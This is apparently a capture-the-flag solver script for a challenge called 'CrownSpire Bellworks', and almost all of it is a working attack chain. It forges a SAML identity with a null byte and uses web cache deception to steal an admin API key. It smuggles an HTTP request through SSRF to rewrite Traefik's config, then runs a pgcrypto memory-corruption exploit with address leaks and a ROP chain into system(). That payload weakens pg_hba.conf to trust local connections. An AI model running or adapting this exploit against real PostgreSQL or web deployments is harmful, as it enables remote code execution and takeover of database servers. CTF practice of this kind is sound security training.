#!/usr/bin/env python3
"""
End-to-end solver for CrownSpire Bellworks.

Dependencies:
  python3 -m pip install requests "psycopg[binary]" pycryptodome
"""

from __future__ import annotations

import argparse
import base64
import json
import re
import secrets
import struct
import sys
import time
from html.parser import HTMLParser
from urllib.parse import urljoin, urlsplit

import requests
import psycopg
from Crypto.Cipher import AES
from Crypto.PublicKey import RSA


AES_KEY = b"\x01" * 16
SOLVER_BUILD = "v4-2026-07-27b (postgres-wait diagnostics + --version)"
EXTERNAL_ASET_HEADER = 0xB1A8DB858EB6EFB3
FAKE_ASET_HEADER = (40 << 34) | (3 << 5) | 3

# Offsets from the exact PostgreSQL 17.7 / Debian glibc binaries in the image.
PG_METHODS_ASET = 0x95EC18
PG_STDERR_COPY = 0x98ADC0
PG_ERROR_CONTEXT = 0x99CE70
LIBC_STDERR = 0x1D4680
LIBC_POP_RDI = 0x277E5
LIBC_SYSTEM = 0x4C490
LIBC_SETCONTEXT_STORED = 0x40FDF
LIBC_EXIT = 0xD43E0


def p32(value: int) -> bytes:
    return struct.pack("<I", value)


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


def u64(data: bytes, offset: int = 0) -> int:
    return struct.unpack_from("<Q", data, offset)[0]


class FormParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.forms: list[dict] = []
        self.current: dict | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        values = dict(attrs)
        if tag.lower() == "form":
            self.current = {
                "action": values.get("action", ""),
                "method": values.get("method", "get").lower(),
                "inputs": {},
            }
            self.forms.append(self.current)
        elif tag.lower() == "input" and self.current is not None:
            name = values.get("name")
            if name:
                self.current["inputs"][name] = values.get("value") or ""

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "form":
            self.current = None


def first_form(html: str) -> dict:
    parser = FormParser()
    parser.feed(html)
    if not parser.forms:
        raise RuntimeError("expected an HTML form but none was present")
    return parser.forms[0]


def normalize_target(raw: str) -> tuple[str, str, int]:
    if "://" not in raw:
        raw = "http://" + raw
    parsed = urlsplit(raw)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise ValueError("target must look like HOST:PORT or http://HOST:PORT")
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    return f"{parsed.scheme}://{parsed.netloc}", parsed.hostname, port


def new_http_session() -> requests.Session:
    session = requests.Session()
    session.trust_env = False
    session.headers["User-Agent"] = "crownspire-solver/1.0"
    return session


def saml_clerk_session(base: str) -> requests.Session:
    session = new_http_session()
    marker = secrets.token_hex(5)
    username = f"scribe-{marker}@vaultrune.valyssar.local\x00outer"
    password = "Bell-" + secrets.token_hex(5)

    response = session.post(
        base + "/signup",
        data={"email": username, "displayName": "Bell Scribe", "password": password},
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise RuntimeError(f"signup failed: HTTP {response.status_code}")

    response = session.get(base + "/login", timeout=10)
    form = first_form(response.text)
    fields = dict(form["inputs"])
    fields.update({"username": username, "password": password})
    response = session.post(
        urljoin(response.url, form["action"]),
        data=fields,
        timeout=10,
    )

    # SimpleSAML emits an auto-submit form carrying the signed assertion.
    for _ in range(3):
        if session.cookies.get("registry_session"):
            break
        form = first_form(response.text)
        response = session.post(
            urljoin(response.url, form["action"]),
            data=form["inputs"],
            timeout=10,
        )
    check = session.get(base + "/appeals", timeout=10)
    if check.status_code != 200 or "Route Inspection" not in check.text:
        raise RuntimeError("SAML truncation did not produce clerk standing")
    return session


def leak_admin_api_key(base: str, clerk: requests.Session) -> str:
    cache_path = (
        "/static/%2e%2e%2Fadmin%2Faccount?c=" + secrets.token_hex(8)
    )
    response = clerk.post(
        base + "/appeals",
        data={"reference": cache_path},
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise RuntimeError(f"appeal submission failed: HTTP {response.status_code}")

    # Poll the uncached clerk page. Fetching cache_path before the bot would
    # poison the cache with our own 403.
    deadline = time.time() + 35
    while time.time() < deadline:
        response = clerk.get(base + "/appeals", timeout=10)
        if cache_path in response.text and 'data-status="reviewed"' in response.text:
            break
        time.sleep(1)
    else:
        raise RuntimeError("review bot did not process the cache-deception path")

    public = new_http_session()
    response = public.get(base + cache_path, timeout=10)
    match = re.search(r'data-api-key="([^"]+)"', response.text)
    if response.status_code != 200 or not match:
        raise RuntimeError(
            f"cached admin account was not recovered: HTTP {response.status_code}, "
            f"X-Cache={response.headers.get('X-Cache')}"
        )
    return match.group(1)


def become_admin(base: str, api_key: str) -> requests.Session:
    password = "Keeper-" + secrets.token_hex(6)
    public = new_http_session()
    response = public.post(
        base + "/api/account/reset-password",
        json={"api_key": api_key, "new_password": password},
        timeout=10,
    )
    if response.status_code != 200:
        raise RuntimeError(f"password reset failed: {response.status_code} {response.text}")

    admin = new_http_session()
    response = admin.post(
        base + "/admin/login",
        data={"username": "warden", "password": password},
        timeout=10,
    )
    check = admin.get(base + "/admin/courier", timeout=10)
    if check.status_code != 200 or "Service Runner" not in check.text:
        raise RuntimeError("warden login failed")
    return admin

def expose_postgres(base: str, admin: requests.Session) -> None:
    dynamic = """tcp:
  routers:
    pg:
      rule: "HostSNI(*)"
      entryPoints: ["web"]
      service: pg
  services:
    pg:
      loadBalancer:
        servers:
          - address: "127.0.0.1:5432"
"""
    inner_body = json.dumps(
        {
            "path": "/etc/traefik/dynamic.yml",
            "data": base64.b64encode(dynamic.encode()).decode(),
        },
        separators=(",", ":"),
    )
    smuggled = (
        "PUT /records/write HTTP/1.1\r\n"
        "Host: inner\r\n"
        f"Content-Length: {len(inner_body.encode())}\r\n"
        "Connection: close\r\n"
        "\r\n"
        + inner_body
    )
    dispatch = {
        # urlsplit validates the public numeric host, while Requests treats the
        # backslash as a path separator and connects to the loopback authority.
        # Keeping this numeric avoids depending on outbound DNS in the target.
        "address": r"http://127.0.0.1:7200\@1.1.1.1/../status",
        "headers": {"X X": "y"},
        "body": smuggled,
    }
    # Fire a few times back-to-back. The write is idempotent (same bytes,
    # same path each time), and a single shot is not reliable: connection
    # reuse on the admin session and the exact moment Traefik's watcher
    # picks up the file both vary run to run. Multiple attempts raise the
    # odds at least one lands before we start polling for PostgreSQL.
    landed = False
    for attempt in range(1, 4):
        try:
            # Once Traefik reloads, the in-flight HTTP response may remain attached
            # to the old router until the outer platform times it out or restores
            # its health check. Move on quickly so the PostgreSQL stages run while
            # the TCP router is active.
            response = admin.post(
                base + "/admin/courier",
                json=dispatch,
                timeout=(5, 2),
            )
            if response.status_code == 200:
                landed = True
            print(f"      dispatch attempt {attempt}/3: HTTP {response.status_code}")
        except (requests.ConnectionError, requests.Timeout) as error:
            # Traefik can reload while the courier response is still crossing it.
            print(f"      dispatch attempt {attempt}/3: {error.__class__.__name__} (expected once it flips)")
            landed = True
            break
        time.sleep(0.4)
    if not landed:
        print("      warning: courier never returned 200 or a connection-drop; the smuggle may not have landed")

    # Diagnostic only: tells us WHICH failure mode we're in if stage 5 later
    # times out. If the HTTP front door still answers normally here, the
    # dynamic.yml overwrite has not taken effect yet (or at all) and waiting
    # longer for PostgreSQL is pointless. If it errors/hangs, the router
    # flipped and we're purely waiting on PostgreSQL's TCP router to attach.
    try:
        probe = requests.get(base + "/", timeout=4)
        print(f"      probe: HTTP front door still answers ({probe.status_code}) -- "
              f"config flip may not have landed yet, or Traefik hasn't reloaded")
    except (requests.ConnectionError, requests.Timeout) as error:
        print(f"      probe: HTTP front door is down ({error.__class__.__name__}) -- "
              f"config flip landed, purely waiting on PostgreSQL now")


def mpi_encode(value: int) -> bytes:
    bits = value.bit_length()
    magnitude = value.to_bytes((bits + 7) // 8, "big") if value else b""
    return struct.pack(">H", bits) + magnitude


def new_packet(tag: int, payload: bytes) -> bytes:
    first = bytes([0xC0 | (tag & 0x3F)])
    length = len(payload)
    if length <= 191:
        encoded = bytes([length])
    elif length <= 8383:
        adjusted = length - 192
        encoded = bytes([192 + (adjusted >> 8), adjusted & 0xFF])
    else:
        encoded = b"\xFF" + struct.pack(">I", length)
    return first + encoded + payload


def generate_rsa() -> dict[str, int]:
    key = RSA.generate(2048)
    return {
        "n": key.n,
        "e": key.e,
        "d": key.d,
        "p": key.p,
        "q": key.q,
        "u": pow(key.p, -1, key.q),
    }


def build_key_data(rsa: dict[str, int]) -> bytes:
    public = (
        b"\x04"
        + struct.pack(">I", int(time.time()))
        + b"\x02"
        + mpi_encode(rsa["n"])
        + mpi_encode(rsa["e"])
    )
    private = b"".join(
        mpi_encode(rsa[name]) for name in ("d", "p", "q", "u")
    )
    secret = b"\x00" + private + struct.pack(">H", sum(private) & 0xFFFF)
    return new_packet(7, public + secret)


def build_tag1_packet(rsa: dict[str, int], session_key: bytes) -> bytes:
    modulus_bytes = (rsa["n"].bit_length() + 7) // 8
    message = b"\x07" + session_key + struct.pack(">H", sum(session_key) & 0xFFFF)
    padding_len = modulus_bytes - len(message) - 2
    if padding_len < 8:
        raise ValueError("crafted RSA message is too large")
    padded = b"\x02" + b"\xFF" * padding_len + b"\x00" + message
    ciphertext = pow(int.from_bytes(padded, "big"), rsa["e"], rsa["n"])
    payload = b"\x03" + b"\x00" * 8 + b"\x02" + mpi_encode(ciphertext)
    return new_packet(1, payload)

def pgp_cfb_encrypt(key: bytes, plaintext: bytes) -> bytes:
    cipher = AES.new(key[:16], AES.MODE_ECB)
    feedback = b"\x00" * 16
    encrypted = bytes(a ^ b for a, b in zip(cipher.encrypt(feedback), plaintext[:16]))
    result = encrypted
    feedback = encrypted
    second = bytes(
        a ^ b for a, b in zip(cipher.encrypt(feedback)[:2], plaintext[16:18])
    )
    result += second
    feedback = encrypted[2:] + second
    position = 18
    while position < len(plaintext):
        block = plaintext[position : position + 16]
        encrypted = bytes(
            a ^ b for a, b in zip(cipher.encrypt(feedback)[: len(block)], block)
        )
        result += encrypted
        feedback = encrypted if len(block) == 16 else encrypted + feedback[len(block) :]
        position += len(block)
    return result


def build_symenc_packet(payload: bytes) -> bytes:
    literal = new_packet(
        11,
        b"b\x00" + struct.pack(">I", int(time.time())) + payload,
    )
    random_prefix = secrets.token_bytes(16)
    plaintext = random_prefix + random_prefix[-2:] + literal
    return new_packet(9, pgp_cfb_encrypt(AES_KEY, plaintext))


class PgCryptoExploit:
    def __init__(self, connection: psycopg.Connection):
        self.connection = connection
        self.rsa = generate_rsa()
        self.private_key = build_key_data(self.rsa)

        session = bytearray(116)
        session[:16] = AES_KEY
        session[32:36] = p32(16)
        session[108:116] = p64(EXTERNAL_ASET_HEADER)
        self.stage1_message = build_tag1_packet(self.rsa, bytes(session))

    def decrypt(self, message: bytes) -> bytes:
        row = self.connection.execute(
            "select pgp_pub_decrypt_bytea(%s,%s)",
            (message, self.private_key),
        ).fetchone()
        return bytes(row[0])

    def calibrated_ctx(self) -> int:
        leaks: list[int] = []
        for _ in range(6):
            try:
                self.decrypt(self.stage1_message)
            except Exception as error:
                match = re.search(r"chunk (0x[0-9a-fA-F]+)", str(error))
                if not match:
                    raise RuntimeError(f"unexpected pgcrypto error: {error}") from error
                leaks.append(int(match.group(1), 16))
        if len(leaks) != 6 or leaks[0] != leaks[3] or leaks[2] != leaks[5]:
            raise RuntimeError(
                "allocator calibration was not periodic: "
                + ", ".join(hex(value) for value in leaks)
            )
        # The next invocation reuses the first/fourth source-MBuf position.
        return leaks[3] - 256

    def arbitrary_read(self, ctx: int, address: int, size: int) -> bytes:
        session = bytearray(236)
        session[:16] = AES_KEY
        session[32:36] = p32(16)
        session[68:76] = p64(ctx + 264)
        session[108:116] = p64(FAKE_ASET_HEADER)
        session[140:148] = p64(ctx + 264)
        session[180:188] = p64(FAKE_ASET_HEADER)
        session[188:196] = p64(address)
        session[196:204] = p64(address + size + 4)
        session[204:212] = p64(address)
        session[212:220] = p64(address + size + 4)

        message = (
            build_tag1_packet(self.rsa, AES_KEY)
            + build_symenc_packet(b"READ")
            + build_tag1_packet(self.rsa, bytes(session))
        )
        return self.decrypt(message)

    def leak_bases(self) -> tuple[int, int]:
        ctx = self.calibrated_ctx()
        block = ctx - 48
        block_dump = self.arbitrary_read(ctx, block - 16, 96)
        aset = u64(block_dump, 12)

        ctx = self.calibrated_ctx()
        aset_dump = self.arbitrary_read(ctx, aset - 16, 64)
        methods = u64(aset_dump, 28)
        postgres_base = methods - PG_METHODS_ASET

        ctx = self.calibrated_ctx()
        stderr_dump = self.arbitrary_read(
            ctx,
            postgres_base + PG_STDERR_COPY - 16,
            64,
        )
        stderr_pointer = u64(stderr_dump, 12)
        libc_base = stderr_pointer - LIBC_STDERR
        return postgres_base, libc_base

    def trigger_rce(self, postgres_base: int, libc_base: int) -> None:
        ctx = self.calibrated_ctx()
        fake_context = ctx + 256
        destination_data = fake_context + 152

        payload = bytearray(800)

        def put_context_qword(offset: int, value: int) -> None:
            start = offset - 156
            payload[start : start + 8] = p64(value)

        pop_rdi = libc_base + LIBC_POP_RDI
        system = libc_base + LIBC_SYSTEM
        exit_process = libc_base + LIBC_EXIT
        fpstate = fake_context + 0x308
        rop_stack = fake_context + 0x200
        command_pointer = fake_context + 0x280

        put_context_qword(0xA0, rop_stack)
        put_context_qword(0xA8, pop_rdi)
        put_context_qword(0xE0, fpstate)
        payload[0x1C0 - 156 : 0x1C4 - 156] = p32(0x1F80)

        fp_offset = 0x308 - 156
        payload[fp_offset : fp_offset + 32] = bytes.fromhex(
            "7f03000000000000ffff000000000000"
            "0000000000000000801f00005445005f"
        )

        for index, value in enumerate(
            [command_pointer, system, pop_rdi, 0, exit_process]
        ):
            put_context_qword(0x200 + index * 8, value)

        command = (
            b"/readflag >/tmp/crownflag;"
            b"sed -i '2i host all all 127.0.0.1/32 trust' "
            b"/var/lib/postgresql/data/pg_hba.conf;"
            b"kill -HUP $(head -1 /var/lib/postgresql/data/postmaster.pid)"
            b"\x00"
        )
        command_offset = 0x280 - 156
        payload[command_offset : command_offset + len(command)] = command

        session = bytearray(236)
        session[:16] = AES_KEY
        session[32:36] = p32(16)
        session[68:76] = p64(
            postgres_base + PG_ERROR_CONTEXT - 112
        )
        session[108:116] = p64(FAKE_ASET_HEADER)
        session[124:132] = p64(fake_context + 24)
        # The final session-key copy lands this at setcontext's true entry.
        session[132:140] = p64(libc_base + LIBC_SETCONTEXT_STORED)
        session[140:148] = p64(fake_context + 8)
        session[180:188] = p64(FAKE_ASET_HEADER)
        session[188:196] = p64(destination_data)
        session[196:204] = p64(destination_data + 4 + len(payload))
        session[204:212] = p64(destination_data)
        session[212:220] = p64(destination_data + 4 + len(payload))
        session[221] = 0  # Do not wipe the ucontext buffer on the error path.

        message = (
            build_tag1_packet(self.rsa, AES_KEY)
            + build_symenc_packet(bytes(payload))
            + build_tag1_packet(self.rsa, bytes(session))
            + new_packet(63, b"")
        )
        try:
            self.decrypt(message)
        except Exception:
            # Expected: the exploited backend exits after system() returns.
            pass


def connect_postgres(host: str, port: int, user: str, timeout_s: float = 600.0):
    last_error: Exception | None = None
    deadline = time.time() + timeout_s
    start = time.time()
    next_log = start
    tries = 0
    while time.time() < deadline:
        tries += 1
        try:
            return psycopg.connect(
                host=host,
                port=port,
                dbname="ctfdb",
                user=user,
                connect_timeout=2,
                autocommit=True,
            )
        except Exception as error:
            last_error = error
            now = time.time()
            if now >= next_log:
                print(f"      still waiting on PostgreSQL ({int(now - start)}s, {tries} tries, ctrl-c to give up): {last_error}")
                next_log = now + 5
            time.sleep(0.5)
    raise RuntimeError(f"PostgreSQL did not become ready after {timeout_s:.0f}s ({tries} tries): {last_error}")


def finish_from_postgres(host: str, port: int) -> str:
    print("[5/7] connecting to the PostgreSQL service exposed by Traefik")
    # Small grace period: give Traefik's file watcher a moment to pick up the
    # dynamic.yml write before the retry loop starts burning attempts.
    time.sleep(2)
    connection = connect_postgres(host, port, "ctf_user")
    version = connection.execute("select version()").fetchone()[0]
    if "PostgreSQL 17.7" not in version:
        raise RuntimeError(f"unexpected PostgreSQL fingerprint: {version}")

    print("[6/7] leaking PostgreSQL and libc bases through CVE-2026-2005")
    exploit = PgCryptoExploit(connection)
    postgres_base, libc_base = exploit.leak_bases()
    print(f"      postgres={postgres_base:#x} libc={libc_base:#x}")
    print("[7/7] executing /readflag and re-entering as the database superuser")
    exploit.trigger_rce(postgres_base, libc_base)

    superuser = connect_postgres(host, port, "postgres", timeout_s=180.0)
    flag = superuser.execute(
        "select pg_read_file('/tmp/crownflag')"
    ).fetchone()[0].strip()
    match = re.search(r"HTB\{[^}\r\n]+\}", flag)
    return match.group(0) if match else flag


def solve(target: str) -> str:
    base, host, port = normalize_target(target)
    print(f"[build] {SOLVER_BUILD}")

    print("[1/7] obtaining clerk standing through the SAML identity mismatch")
    clerk = saml_clerk_session(base)

    print("[2/7] waiting for the review bot and recovering the cached admin key")
    api_key = leak_admin_api_key(base, clerk)

    print("[3/7] resetting and authenticating the warden account")
    admin = become_admin(base, api_key)

    print("[4/7] smuggling PUT /records/write through the courier")
    expose_postgres(base, admin)

    return finish_from_postgres(host, port)


def main() -> None:
    parser = argparse.ArgumentParser(description="Solve CrownSpire Bellworks")
    parser.add_argument("target", nargs="?", help="challenge HOST:PORT or URL")
    parser.add_argument(
        "--resume-postgres",
        action="store_true",
        help="resume at stage 5 after Traefik has already exposed PostgreSQL",
    )
    parser.add_argument(
        "--version",
        action="store_true",
        help="print the build marker and exit (no target needed)",
    )
    args = parser.parse_args()
    if args.version:
        print(SOLVER_BUILD)
        return
    if not args.target:
        parser.error("the following arguments are required: target")
    try:
        if args.resume_postgres:
            _, host, port = normalize_target(args.target)
            print(f"[build] {SOLVER_BUILD}")
            flag = finish_from_postgres(host, port)
        else:
            flag = solve(args.target)
    except KeyboardInterrupt:
        raise
    except Exception as error:
        print(f"[-] {error}", file=sys.stderr)
        raise SystemExit(1)
    print(f"\n[+] FLAG: {flag}")


if __name__ == "__main__":
    main()